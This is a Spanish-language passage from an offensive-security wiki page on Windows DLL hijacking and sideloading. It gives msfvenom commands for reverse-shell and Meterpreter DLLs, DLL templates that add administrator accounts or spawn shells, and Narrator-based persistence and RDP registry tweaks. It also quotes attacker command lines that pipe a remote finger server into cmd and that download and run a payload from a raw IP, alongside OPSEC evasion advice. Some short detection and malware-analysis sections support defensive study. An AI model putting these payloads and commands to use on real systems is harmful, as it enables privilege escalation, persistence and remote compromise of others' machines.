- **`<etwEnable enabled="false"/>`** resulta especialmente interesante porque el **CLR deshabilita su propia visibilidad de ETW** mediante la configuración, en lugar de que el implante aplique un parche en memoria a `EtwEventWrite`.

Patrón operativo observado en campañas recientes:
- La fase 1 deposita `setup.exe`, `setup.exe.config` y ensamblados locales.
- La fase 2 los copia en una carpeta de **actualizaciones de AppData** que parece legítima, cambia el nombre del anfitrión por algo como `update.exe` y lo vuelve a iniciar mediante una **tarea programada**.
- La fase 3 verifica el contexto de ejecución (por ejemplo, que el proceso principal esperado sea `svchost.exe`, iniciado por el Programador de tareas) antes de cargar la DLL o exportación final del RAT.

Ideas para la búsqueda:
- **Ejecutables .NET** firmados o legítimos por otros motivos que se ejecutan junto a archivos **`.config`** sospechosos en ubicaciones en las que los usuarios pueden escribir.
- Archivos `.config` que contienen **`appDomainManagerAssembly`**, **`appDomainManagerType`**, **`probing privatePath="."`**, **`bypassTrustedAppStrongNames`**, o **`etwEnable enabled="false"`**.
- Tareas programadas que vuelven a iniciar binarios de actualización renombrados desde **`%LOCALAPPDATA%`** o directorios específicos de la aplicación como `\bin\update\`.
- Cadenas de procesos principales y secundarios en las que una tarea programada inicia un anfitrión .NET de confianza que carga de inmediato ensamblados de terceros desde su propio directorio.

#### <span class="translation-source-anchor" id="exceptions-on-dll-search-order-from-windows-docs"></span>Excepciones al orden de búsqueda de DLL según la documentación de Windows

En la documentación de Windows se indican ciertas excepciones al orden de búsqueda estándar de las DLL:

- Cuando se encuentra una **DLL cuyo nombre coincide con el de otra que ya está cargada en memoria** , el sistema omite la búsqueda habitual. En su lugar, comprueba si hay una redirección y un manifiesto antes de recurrir a la DLL que ya está en memoria. **En este escenario, el sistema no busca la DLL**.
- Si la DLL se reconoce como una **DLL conocida** para la versión actual de Windows, el sistema utilizará su versión de la DLL conocida, junto con cualquiera de sus DLL dependientes, **sin realizar el proceso de búsqueda**. La clave del Registro **HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs** contiene una lista de estas DLL conocidas.
- Si una **DLL tiene dependencias**, la búsqueda de estas DLL dependientes se realiza como si solo se hubieran indicado mediante sus **nombres de módulo**, independientemente de que la DLL inicial se haya identificado mediante una ruta completa.

### <span class="translation-source-anchor" id="escalating-privileges"></span>Escalada de privilegios

**Requisitos**:

- Identificar un proceso que se ejecute o vaya a ejecutarse con **privilegios diferentes** (movimiento horizontal o lateral) y al que le **falte una DLL**.
- Asegúrese de que haya **acceso de escritura** para cualquier **directorio** en el que se **busque** la **DLL** . Esta ubicación podría ser el directorio del ejecutable o un directorio dentro de la ruta del sistema.

De forma predeterminada, estos requisitos previos son poco comunes: los ejecutables con privilegios no suelen tener dependencias de DLL ausentes, y los usuarios estándar normalmente no pueden escribir en los directorios de la ruta de búsqueda del sistema. Aun así, los entornos mal configurados pueden presentar ambas condiciones.\
Si se cumplen los requisitos, consulta el proyecto [UACME](https://github.com/hfiref0x/UACME). Aunque su objetivo principal es eludir UAC, contiene pruebas de concepto de secuestro de DLL para versiones específicas de Windows que a menudo pueden adaptarse al directorio con permisos de escritura que encontraste.

Ten en cuenta que puedes **comprobar tus permisos en una carpeta** con:<sup>[[5]](#references)</sup>

```bash
accesschk.exe -dqv "C:\Python27"
icacls "C:\Python27"
```

Y **comprobar los permisos de todas las carpetas incluidas en PATH**:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

También puedes comprobar las importaciones de un ejecutable y las exportaciones de una DLL con:

```bash
dumpbin /imports C:\path\Tools\putty\Putty.exe
dumpbin /export /path/file.dll
```

Para obtener una guía completa sobre cómo **aprovechar el secuestro de DLL para escalar privilegios** con permisos de escritura en una **carpeta de la ruta del sistema** , consulta:


{{#ref}}
writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

### <span class="translation-source-anchor" id="automated-tools"></span>Herramientas automatizadas

[**Winpeas** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)comprobará si tienes permisos de escritura en alguna carpeta incluida en PATH del sistema.\
Otras herramientas automatizadas interesantes para detectar esta vulnerabilidad son las **funciones de PowerSploit**: _Find-ProcessDLLHijack_, _Find-PathDLLHijack_ y _Write-HijackDll._

### <span class="translation-source-anchor" id="example"></span>Ejemplo

Si encuentras un escenario explotable, una de las cosas más importantes para explotarlo correctamente será **crear una DLL que exporte al menos todas las funciones que el ejecutable importará de ella**. En cualquier caso, ten en cuenta que el secuestro de DLL resulta útil para [escalar del nivel de integridad medio al alto **(eludiendo UAC)**](../../authentication-credentials-uac-and-efs/index.html#uac) o de[ **integridad alta a SYSTEM**](../index.html#from-high-integrity-to-system). Puedes encontrar un ejemplo de **cómo crear una DLL válida** en este estudio sobre el secuestro de DLL centrado en la ejecución mediante secuestro de DLL: [**https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows**](https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows).\
Además, en la **siguiente sección** puedes encontrar algunos **códigos DLL básicos** que pueden ser útiles como **plantillas** o para crear una **DLL con funciones no requeridas exportadas**.

## <span class="translation-source-anchor" id="creating-and-compiling-dlls"></span>**Crear y compilar DLL**

### <span class="translation-source-anchor" id="dll-proxifying"></span>**Creación de proxies de DLL**

Básicamente, un **proxy de DLL** es una DLL capaz de **ejecutar tu código malicioso al cargarse** , pero también de **exponer** y **funcionar** como se **esperaba** al **redirigir todas las llamadas a la biblioteca real**.

Con la herramienta [**DLLirant**](https://github.com/redteamsocietegenerale/DLLirant) o [**Spartacus**](https://github.com/Accenture/Spartacus) puedes **indicar un ejecutable y seleccionar la biblioteca** que quieres convertir en proxy y **generar una DLL proxy** , o **indicar la DLL** y **generar una DLL proxy**.

### **Meterpreter**

**Obtener una shell inversa (x64):**

```bash
msfvenom -p windows/x64/shell/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Obtener un Meterpreter (x86):**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Crear un usuario (x86; no vi una versión x64):**

```bash
msfvenom -p windows/adduser USER=privesc PASS=Attacker@123 -f dll -o msf.dll
```

### <span class="translation-source-anchor" id="your-own"></span>El tuyo

En muchos casos, la DLL que compiles debe **exportar todas las funciones importadas por el proceso víctima**. Si falta una exportación necesaria, el binario no puede resolverla y el exploit falla.

<details>
<summary>Plantilla de DLL en C (Win10)</summary>

```c
// Tested in Win10
// i686-w64-mingw32-g++ dll.c -lws2_32 -o srrstr.dll -shared
#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    switch(dwReason){
        case DLL_PROCESS_ATTACH:
            system("whoami > C:\\users\\username\\whoami.txt");
            WinExec("calc.exe", 0); //This doesn't accept redirections like system
            break;
        case DLL_PROCESS_DETACH:
            break;
        case DLL_THREAD_ATTACH:
            break;
        case DLL_THREAD_DETACH:
            break;
    }
    return TRUE;
}
```

</details>

```c
// For x64 compile with: x86_64-w64-mingw32-gcc windows_dll.c -shared -o output.dll
// For x86 compile with: i686-w64-mingw32-gcc windows_dll.c -shared -o output.dll

#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    if (dwReason == DLL_PROCESS_ATTACH){
        system("cmd.exe /k net localgroup administrators user /add");
        ExitProcess(0);
    }
    return TRUE;
}
```

<details>
<summary>Ejemplo de DLL en C++ con creación de usuario</summary>

```c
//x86_64-w64-mingw32-g++ -c -DBUILDING_EXAMPLE_DLL main.cpp
//x86_64-w64-mingw32-g++ -shared -o main.dll main.o -Wl,--out-implib,main.a

#include <windows.h>

int owned()
{
  WinExec("cmd.exe /c net user cybervaca Password01 ; net localgroup administrators cybervaca /add", 0);
  exit(0);
  return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL,DWORD fdwReason, LPVOID lpvReserved)
{
  owned();
  return 0;
}
```

</details>

<details>
<summary>DLL alternativa en C con entrada de subproceso</summary>

```c
//Another possible DLL
// i686-w64-mingw32-gcc windows_dll.c -shared -lws2_32 -o output.dll

#include<windows.h>
#include<stdlib.h>
#include<stdio.h>

void Entry (){ //Default function that is executed when the DLL is loaded
    system("cmd");
}

BOOL APIENTRY DllMain (HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call){
        case DLL_PROCESS_ATTACH:
            CreateThread(0,0, (LPTHREAD_START_ROUTINE)Entry,0,0,0);
            break;
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DEATCH:
            break;
    }
    return TRUE;
}
```

</details>

### <span class="translation-source-anchor" id="nativeaot-dll-with-export-triggered-initialization"></span>DLL NativeAOT con inicialización activada por exportación

Una **biblioteca compartida .NET NativeAOT** autocontenida se puede usar como DLL nativa plantada sin implementar un `DllMain` explícito. Exporta métodos estáticos de C# con `[UnmanagedCallersOnly(EntryPoint = "...")]`; cuando el host nativo llama a uno de estos puntos de entrada generados por el compilador, NativeAOT inicializa el módulo y se ejecuta un método `[ModuleInitializer]` antes del cuerpo de C# exportado. La salida no requiere que haya instalado un entorno de ejecución de .NET por separado.<sup>[[26]](#references)[[27]](#references)[[28]](#references)[[29]](#references)</sup>

La DLL sigue necesitando los **nombres de exportación y las firmas compatibles con la ABI** que el host seleccionado realmente invoque. Los stubs mínimos pueden bastar para activar la inicialización, pero las exportaciones que falten pueden impedir la carga y una firma incorrecta puede corromper la llamada. Enumera las importaciones del host y valida el resultado con `dumpbin /exports payload.dll` antes de cambiar el nombre de la salida por el nombre de dependencia que espera el host.<sup>[[26]](#references)[[28]](#references)</sup>

<details>
<summary>DLL exportada mínima de NativeAOT</summary>

```csharp
using System;
using System.IO;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;

internal static class Bootstrap
{
    [ModuleInitializer]
    internal static void Start()
    {
        File.WriteAllText(Path.Combine(Path.GetTempPath(), "nativeaot-sideload.txt"),
                          Environment.ProcessPath ?? "loaded");
    }
}

public static class Exports
{
    [UnmanagedCallersOnly(EntryPoint = "LoadLibraryShim")]
    public static nint LoadLibraryShim() => 0;
}
```

</details>

Configura el proyecto como una biblioteca compartida nativa de Windows autocontenida:<sup>[[26]](#references)[[27]](#references)</sup>

```xml
<PropertyGroup>
  <TargetFramework>net7.0</TargetFramework>
  <PublishAot>true</PublishAot>
  <NativeLib>Shared</NativeLib>
  <SelfContained>true</SelfContained>
  <RuntimeIdentifier>win-x64</RuntimeIdentifier>
</PropertyGroup>
```

```powershell
dotnet publish .\SideloadPoc.csproj -c Release -r win-x64
dumpbin /exports .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll
Copy-Item .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll .\<expected-name>.dll
```

Coloca la DLL con el nombre cambiado junto al ejecutable vulnerable copiado e inicia el proceso anfitrión mediante la ruta de código que llama a la exportación compatible. Este enfoque de inicialización evita colocar tareas complejas directamente en `DllMain`, pero las condiciones previas para la carga lateral no cambian: el cargador debe resolver la dependencia por nombre, seleccionar el directorio de la aplicación, y no resolverla primero mediante KnownDLLs, un módulo ya cargado, la redirección SxS o las marcas restringidas `LOAD_LIBRARY_SEARCH_*`.<sup>[[26]](#references)[[30]](#references)</sup>

Para ver plantillas nativas convencionales, consulta [cargas útiles de Windows en C](../windows-c-payloads.md). Una primera etapa cargada lateralmente puede realizar después el [vaciado de procesos](../../../reversing/common-api-used-in-malware.md#process-hollowing-aka-runpe), pero se trata de una técnica de inyección independiente, no de una parte de la resolución de DLL.

## <span class="translation-source-anchor" id="detection-dll-masquerading-library-loads"></span>Detección: cargas de bibliotecas con suplantación de DLL

Elastic Defend 9.5.0 enriquece un evento de carga de biblioteca con `dll.Ext.defense_evasions: "DLL Hijack: Masquerading"` cuando el archivo cargado no está firmado por Microsoft y su nombre coincide con el inventario en caché de Elastic de nombres de DLL de Windows y del sistema. Esto traslada al sensor del endpoint el inventario de nombres de archivo y el análisis de ubicación del sistema y de firmas; por tanto, el EQL principal puede reducirse a:<sup>[[26]](#references)</sup>

```text
library where host.os.type == "windows" and event.action == "load" and
  dll.Ext.defense_evasions : "DLL Hijack: Masquerading"
```

Considera este enriquecimiento como un indicador de gran valor, no como una prueba por sí solo. Aumenta la confianza cuando un proceso anfitrión firmado carga la DLL desde su propio directorio **con permisos de escritura para el usuario** , la DLL no está firmada o no es de confianza, y `dll.Ext.relative_file_creation_time` muestra que se creó poco antes de cargarse. Limita las exclusiones a la combinación exacta de editor + proceso anfitrión + ruta de instalación; no suprimas globalmente los nombres de DLL coincidentes, ya que los instaladores y las aplicaciones legítimos pueden incluir bibliotecas privadas con nombres similares a los del sistema.<sup>[[26]](#references)</sup>

En los sensores que no cuentan con ese enriquecimiento, aproxima este comportamiento correlacionando un nombre de DLL coincidente con una ruta de carga ajena al sistema, una firma de Microsoft ausente o no confiable, y un intervalo breve entre la creación del archivo y su carga. Esto requiere mantener un inventario de nombres de DLL y aplicar exclusiones acotadas para `%SystemRoot%\\System32`, `SysWOW64`, `WinSxS` y otras rutas de implementación aprobadas.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="case-study-narrator-onecore-tts-localization-dll-hijack-accessibilityats"></span>Caso práctico: secuestro de la DLL de localización TTS OneCore de Narrator (accesibilidad/tecnologías de asistencia)

Narrator.exe de Windows sigue buscando al iniciarse una DLL de localización predecible y específica del idioma, que puede secuestrarse para ejecutar código arbitrario y lograr persistencia.<sup>[[7]](#references)</sup>

Datos clave
- Ruta de búsqueda (versiones actuales): `%windir%\System32\speech_onecore\engines\tts\msttsloc_onecoreenus.dll` (EN-US).
- Ruta heredada (versiones anteriores): `%windir%\System32\speech\engine\tts\msttslocenus.dll`.
- Si existe una DLL controlada por un atacante en una ruta OneCore con permisos de escritura, se carga y se ejecuta `DllMain(DLL_PROCESS_ATTACH)`. No se requieren exportaciones.

Detección con Procmon
- Filtro: `Process Name is Narrator.exe` y `Operation is Load Image` o `CreateFile`.
- Inicia Narrator y observa el intento de carga desde la ruta anterior.

DLL mínima
```c
// Build as msttsloc_onecoreenus.dll and place in the OneCore TTS path
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    // Optional OPSEC: DisableThreadLibraryCalls(h);
    // Suspend/quiet Narrator main thread, then run payload
    // (see PoC for implementation details)
  }
  return TRUE;
}
```

Silencio OPSEC
- Un secuestro ingenuo hará que la interfaz hable o resalte elementos. Para que no haga ruido, al conectarte enumera los hilos de Narrador, abre el hilo principal (`OpenThread(THREAD_SUSPEND_RESUME)`) y suspéndelo con `SuspendThread`; continúa en tu propio hilo. Consulta el PoC para ver el código completo.<sup>[[8]](#references)</sup>

Activación y persistencia mediante la configuración de Accesibilidad
- Contexto del usuario (HKCU): `reg add "HKCU\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Winlogon/SISTEMA (HKLM): `reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Con lo anterior, al iniciar Narrador se carga la DLL implantada. En el escritorio seguro (pantalla de inicio de sesión), pulsa CTRL+WIN+ENTER para iniciar Narrador; la DLL se ejecuta como SYSTEM en el escritorio seguro.

Ejecución de SYSTEM activada mediante RDP (movimiento lateral)
- Permitir la capa de seguridad RDP clásica: `reg add "HKLM\System\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" /v SecurityLayer /t REG_DWORD /d 0 /f`
- Conéctate al host por RDP y, en la pantalla de inicio de sesión, pulsa CTRL+WIN+ENTER para iniciar Narrador; la DLL se ejecutará como SYSTEM en el escritorio seguro.
- La ejecución se detiene al cerrarse la sesión RDP: inyecta o migra el proceso cuanto antes.

Aporta tu propia herramienta de accesibilidad (BYOA)
- Puedes clonar una entrada del Registro de una herramienta de accesibilidad (AT) integrada (p. ej., CursorIndicator), modificarla para que apunte a un binario o una DLL arbitrarios, importarla y, después, establecer `configuration` con el nombre de esa AT. Esto permite ejecutar código arbitrario mediante el marco de Accesibilidad.

Notas
- Escribir en `%windir%\System32` y cambiar valores de HKLM requiere permisos de administrador.
- Toda la lógica de la carga útil puede estar en `DLL_PROCESS_ATTACH`; no se necesitan exportaciones.

## <span class="translation-source-anchor" id="case-study-cve-2025-1729---privilege-escalation-using-tpqmassistantexe"></span>Caso práctico: CVE-2025-1729: escalada de privilegios mediante TPQMAssistant.exe

Este caso demuestra el **secuestro fantasma de DLL** en el menú rápido de TrackPoint de Lenovo (`TPQMAssistant.exe`), registrado como **CVE-2025-1729**.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="vulnerability-details"></span>Detalles de la vulnerabilidad

- **Componente**: `TPQMAssistant.exe`, ubicado en `C:\ProgramData\Lenovo\TPQM\Assistant\`.
- **Tarea programada**: `Lenovo\TrackPointQuickMenu\Schedule\ActivationDailyScheduleTask` se ejecuta diariamente a las 9:30 a. m. en el contexto del usuario que ha iniciado sesión.
- **Permisos del directorio**: `CREATOR OWNER` tiene permisos de escritura, lo que permite a los usuarios locales colocar archivos arbitrarios.
- **Comportamiento de búsqueda de DLL**: intenta cargar `hostfxr.dll` primero desde su directorio de trabajo y registra "NAME NOT FOUND" si no la encuentra, lo que indica que se da prioridad a la búsqueda en el directorio local.

### <span class="translation-source-anchor" id="exploit-implementation"></span>Implementación del exploit

Un atacante puede colocar una DLL `hostfxr.dll` maliciosa en el mismo directorio y aprovechar la ausencia de la DLL para ejecutar código en el contexto del usuario:

```c
#include <windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        // Payload: display a message box (proof-of-concept)
        MessageBoxA(NULL, "DLL Hijacked!", "TPQM", MB_OK);
    }
    return TRUE;
}
```

### <span class="translation-source-anchor" id="attack-flow"></span>Flujo de ataque

1. Como usuario estándar, coloca `hostfxr.dll` en `C:\ProgramData\Lenovo\TPQM\Assistant\`.
2. Espera a que la tarea programada se ejecute a las 9:30 a. m. en el contexto del usuario actual.
3. Si hay una cuenta de administrador con sesión iniciada cuando se ejecuta la tarea, la DLL maliciosa se ejecuta en la sesión del administrador con integridad media.
4. Encadena técnicas estándar para eludir UAC y elevar los privilegios desde integridad media hasta SYSTEM.

## <span class="translation-source-anchor" id="case-study-msi-customaction-dropper--dll-side-loading-via-signed-host-wsc_proxyexe"></span>Caso práctico: dropper de CustomAction de MSI + carga lateral de DLL mediante un host firmado (wsc_proxy.exe)

Los actores de amenazas suelen combinar droppers basados en MSI con la carga lateral de DLL para ejecutar cargas útiles en un proceso firmado y de confianza.<sup>[[10]](#references)</sup>

Descripción general de la cadena
- El usuario descarga un MSI. Una CustomAction se ejecuta silenciosamente durante la instalación mediante interfaz gráfica (por ejemplo, LaunchApplication o una acción de VBScript) y reconstruye la siguiente etapa a partir de recursos incrustados.
- El dropper escribe un EXE legítimo y firmado y una DLL maliciosa en el mismo directorio (pareja de ejemplo: wsc_proxy.exe firmado por Avast + wsc.dll controlada por el atacante).
- Cuando se inicia el EXE firmado, el orden de búsqueda de DLL de Windows carga primero wsc.dll desde el directorio de trabajo, lo que ejecuta código del atacante bajo un proceso principal firmado (ATT&CK T1574.001).

Análisis de MSI (qué buscar)
- Tabla CustomAction:
  - Busca entradas que ejecuten archivos ejecutables o VBScript. Patrón sospechoso de ejemplo: LaunchApplication ejecutando un archivo incrustado en segundo plano.
  - En Orca (Microsoft Orca.exe), inspecciona las tablas CustomAction, InstallExecuteSequence y Binary.
- Cargas útiles incrustadas/divididas en el CAB del MSI:
  - Extracción administrativa: msiexec /a package.msi /qb TARGETDIR=C:\out
  - O usa lessmsi: lessmsi x package.msi C:\out
  - Busca varios fragmentos pequeños que se concatenan y descifran mediante una CustomAction de VBScript. Flujo habitual:

```vb
' VBScript CustomAction (high level)
' 1) Read multiple fragment files from the embedded CAB (e.g., f0.bin, f1.bin, ...)
' 2) Concatenate with ADODB.Stream or FileSystemObject
' 3) Decrypt using a hardcoded password/key
' 4) Write reconstructed PE(s) to disk (e.g., wsc_proxy.exe and wsc.dll)
```

Carga lateral práctica con wsc_proxy.exe
- Coloca estos dos archivos en la misma carpeta:
  - wsc_proxy.exe: host legítimo firmado (Avast). El proceso intenta cargar wsc.dll por nombre desde su directorio.
  - wsc.dll: DLL del atacante. Si no se necesitan exportaciones específicas, DllMain puede ser suficiente; de lo contrario, crea una DLL proxy y reenvía las exportaciones necesarias a la biblioteca genuina mientras ejecutas la carga útil en DllMain.
- Crea una carga útil mínima de DLL:

```c
// x64: x86_64-w64-mingw32-gcc payload.c -shared -o wsc.dll
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    WinExec("cmd.exe /c whoami > %TEMP%\\wsc_sideload.txt", SW_HIDE);
  }
  return TRUE;
}
```

- Para cumplir los requisitos de exportación, usa un framework de proxy (por ejemplo, DLLirant/Spartacus) para generar una DLL de reenvío que también ejecute tu carga útil.

- Esta técnica depende de la resolución de nombres de DLL por parte del binario anfitrión. Si el anfitrión usa rutas absolutas o indicadores de carga segura (p. ej., LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories), el secuestro puede fallar.
- KnownDLLs, SxS y las exportaciones reenviadas pueden influir en la precedencia y deben tenerse en cuenta al elegir el binario anfitrión y el conjunto de exportaciones.

## <span class="translation-source-anchor" id="signed-triads--encrypted-payloads-shadowpad-case-study"></span>Tríadas firmadas + cargas útiles cifradas (estudio de caso de ShadowPad)

Check Point describió cómo Ink Dragon implementa ShadowPad mediante una **tríada de tres archivos** para camuflarse como software legítimo y mantener cifrada en el disco la carga útil principal:<sup>[[12]](#references)</sup>

1. **Archivo EXE anfitrión firmado** – se abusa de proveedores como AMD, Realtek o NVIDIA (`vncutil64.exe`, `ApplicationLogs.exe`, `msedge_proxyLog.exe`). Los atacantes cambian el nombre del ejecutable para que parezca un binario de Windows (por ejemplo, `conhost.exe`), pero la firma Authenticode sigue siendo válida.
2. **DLL de carga maliciosa** – se deposita junto al EXE con un nombre esperado (`vncutil64loc.dll`, `atiadlxy.dll`, `msedge_proxyLogLOC.dll`). La DLL suele ser un binario MFC ofuscado con el framework ScatterBrain; su única función es localizar el blob cifrado, descifrarlo y asignar ShadowPad de forma reflectiva.
3. **Blob de carga útil cifrada** – a menudo se almacena como `<name>.tmp` en el mismo directorio. Tras asignar en memoria la carga útil descifrada, el cargador elimina el archivo TMP para destruir las pruebas forenses.

Notas sobre las tácticas:

* Cambiar el nombre del EXE firmado (manteniendo el `OriginalFileName` original en el encabezado PE) permite que se haga pasar por un binario de Windows y conserve la firma del proveedor, así que replica la costumbre de Ink Dragon de depositar binarios que parecen `conhost.exe` pero que en realidad son utilidades de AMD/NVIDIA.
* Como el ejecutable sigue siendo de confianza, la mayoría de los controles de listas de permitidos solo requieren que tu DLL maliciosa esté junto a él. Céntrate en personalizar la DLL de carga; por lo general, el archivo principal firmado puede ejecutarse sin modificaciones.
* El descifrador de ShadowPad espera que el blob TMP esté junto al cargador y que tenga permisos de escritura para poder sobrescribir el archivo con ceros después de asignarlo. Mantén el directorio con permisos de escritura hasta que se cargue la carga útil; una vez en memoria, puedes eliminar el archivo TMP sin riesgo por motivos de OPSEC.

## <span class="translation-source-anchor" id="payload-embedded-in-a-modified-side-loading-host"></span>Carga útil incrustada en un ejecutable anfitrión modificado

A diferencia de un diseño de carga lateral con un blob cifrado independiente, esta variante almacena código de shell cifrado con XOR **dentro de un ejecutable anfitrión modificado**. Cuando el ejecutable carga lateralmente la DLL de carga adyacente, la DLL lee y descifra esa etapa incrustada y la ejecuta en memoria. Se requieren ambos archivos: reemplazar el ejecutable modificado por una copia sin modificar elimina la etapa incrustada. No supongas que el anfitrión conserva su firma o hash original.<sup>[[37]](#references)</sup>

## <span class="translation-source-anchor" id="lolbas-stager--staged-archive-sideloading-chain-finger--tarcurl--wmi"></span>Cadena de carga mediante LOLBAS y carga lateral de un archivo por etapas (finger → tar/curl → WMI)

Los operadores combinan la carga lateral de DLL con LOLBAS para que el único artefacto personalizado en el disco sea la DLL maliciosa junto al EXE de confianza:<sup>[[1]](#references)</sup>

- **Cargador de comandos remotos (Finger):** PowerShell oculto inicia `cmd.exe /c`, obtiene comandos de un servidor Finger y los canaliza a `cmd`:

  ```powershell
  powershell.exe Start-Process cmd -ArgumentList '/c finger Galo@91.193.19.108 | cmd' -WindowStyle Hidden
  ```
  - `finger user@host` obtiene texto por TCP/79; `| cmd` ejecuta la respuesta del servidor, lo que permite a los operadores cambiar la segunda etapa desde el servidor.

- **Descarga y extracción integradas:** descarga un archivo con una extensión inocua, descomprímelo y prepara el objetivo de carga lateral y la DLL en una carpeta aleatoria de `%LocalAppData%`:

  ```powershell
  $base = "$Env:LocalAppData"; $dir = Join-Path $base (Get-Random); curl -s -L -o "$dir.pdf" 79.141.172.212/tcp; mkdir "$dir"; tar -xf "$dir.pdf" -C "$dir"; $exe = "$dir\intelbq.exe"
  ```
  - `curl -s -L` oculta el progreso y sigue las redirecciones; `tar -xf` usa el tar integrado de Windows.

- **Ejecución mediante WMI/CIM:** inicia el EXE mediante WMI para que la telemetría muestre un proceso creado por CIM mientras carga la DLL ubicada en el mismo directorio:

  ```powershell
  Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = "`"$exe`""}
  ```
  - Funciona con binarios que prefieren las DLL locales (p. ej., `intelbq.exe`, `nearby_share.exe`); la carga útil (p. ej., Remcos) se ejecuta con el nombre de confianza.

- **Búsqueda de amenazas:** genera una alerta sobre `forfiles` cuando aparecen juntos `/p`, `/m` y `/c`; es poco común fuera de los scripts de administración.


## <span class="translation-source-anchor" id="case-study-nsis-dropper--bitdefender-submission-wizard-sideload-chrysalis"></span>Estudio de caso: dropper NSIS + carga lateral de Bitdefender Submission Wizard (Chrysalis)

Una intrusión reciente de Lotus Blossom abusó de una cadena de actualización de confianza para distribuir un dropper empaquetado con NSIS que preparaba una carga lateral de DLL y cargas útiles completamente en memoria.<sup>[[13]](#references)</sup>

Flujo de las tácticas
- `update.exe` (NSIS) crea `%AppData%\Bluetooth`, lo marca como **HIDDEN**, deposita un Bitdefender Submission Wizard renombrado, `BluetoothService.exe`, una `log.dll` maliciosa y un blob cifrado `BluetoothService`, y luego inicia el EXE.
- El EXE anfitrión importa `log.dll` y llama a `LogInit`/`LogWrite`. `LogInit` carga el blob mediante mmap; `LogWrite` lo descifra con un flujo personalizado basado en LCG (constantes **0x19660D** / **0x3C6EF35F**, material de clave derivado de un hash previo), sobrescribe el búfer con shellcode en texto plano, libera los temporales y salta a él.
- Para evitar una IAT, el cargador resuelve las API mediante el hash de los nombres de exportación usando **la base FNV-1a 0x811C9DC5 + el primo 0x1000193**, y luego aplica una mezcla final al estilo Murmur (**0x85EBCA6B**) y compara con hashes de destino con sal.

Shellcode principal (Chrysalis)
- Descifra un módulo principal similar a un PE repitiendo operaciones de suma/XOR/resta con la clave `gQ2JR&9;` en cinco pasadas y, después, carga dinámicamente `Kernel32.dll` → `GetProcAddress` para completar la resolución de importaciones.
- Reconstruye cadenas con nombres de DLL en tiempo de ejecución mediante transformaciones de rotación de bits/XOR por carácter y, después, carga `oleaut32`, `advapi32`, `shlwapi`, `user32`, `wininet`, `ole32`, `shell32`.
- Usa un segundo resolutor que recorre **PEB → InMemoryOrderModuleList**, analiza cada tabla de exportación en bloques de 4 bytes con una mezcla al estilo Murmur y solo recurre a `GetProcAddress` si no encuentra el hash.

Configuración integrada y C2
- La configuración reside dentro del archivo `BluetoothService` depositado en **el desplazamiento 0x30808** (tamaño **0x980**) y se descifra con RC4 usando la clave `qwhvb^435h&*7`, lo que revela la URL de C2 y el User-Agent.
- Las balizas crean un perfil del host delimitado por puntos, anteponen la etiqueta `4Q` y luego lo cifran con RC4 usando la clave `vAuig34%^325hGV` antes de usar `HttpSendRequestA` a través de HTTPS. Las respuestas se descifran con RC4 y se distribuyen mediante una selección por etiqueta (`4T` shell, `4V` ejecución de procesos, `4W/4X` escritura de archivos, `4Y` lectura/exfiltración, `4\\` desinstalación, `4` enumeración de unidades/archivos y casos de transferencia por fragmentos).
- El modo de ejecución depende de los argumentos de la CLI: sin argumentos = instalar persistencia (servicio/clave Run) que apunta a `-i`; `-i` vuelve a iniciar el proceso con `-k`; `-k` omite la instalación y ejecuta la carga útil.

Se observó un cargador alternativo
- La misma intrusión dejó Tiny C Compiler y ejecutó `svchost.exe -nostdlib -run conf.c` desde `C:\ProgramData\USOShared\`, con `libtcc.dll` en el mismo directorio. El código fuente C proporcionado por el atacante incluía shellcode, se compiló y se ejecutó en memoria, sin escribir un PE en el disco. Se puede reproducir con:

```cmd
C:\ProgramData\USOShared\tcc.exe -nostdlib -run conf.c
```

- Esta fase de compilación y ejecución basada en TCC importó `Wininet.dll` en tiempo de ejecución y obtuvo shellcode de segunda fase desde una URL codificada de forma rígida, lo que proporcionó un cargador flexible que se hace pasar por una ejecución del compilador.

## <span class="translation-source-anchor" id="signed-host-sideloading-with-export-proxying--host-thread-parking"></span>Carga lateral de una DLL desde un host firmado, con proxy de exportaciones y suspensión de hilos del host

Algunas cadenas de carga lateral de DLL incorporan **mejoras de estabilidad** para que el host legítimo siga activo el tiempo suficiente como para cargar correctamente las fases posteriores, en lugar de fallar después de cargar la DLL maliciosa.<sup>[[11]](#references)</sup>

Patrón observado
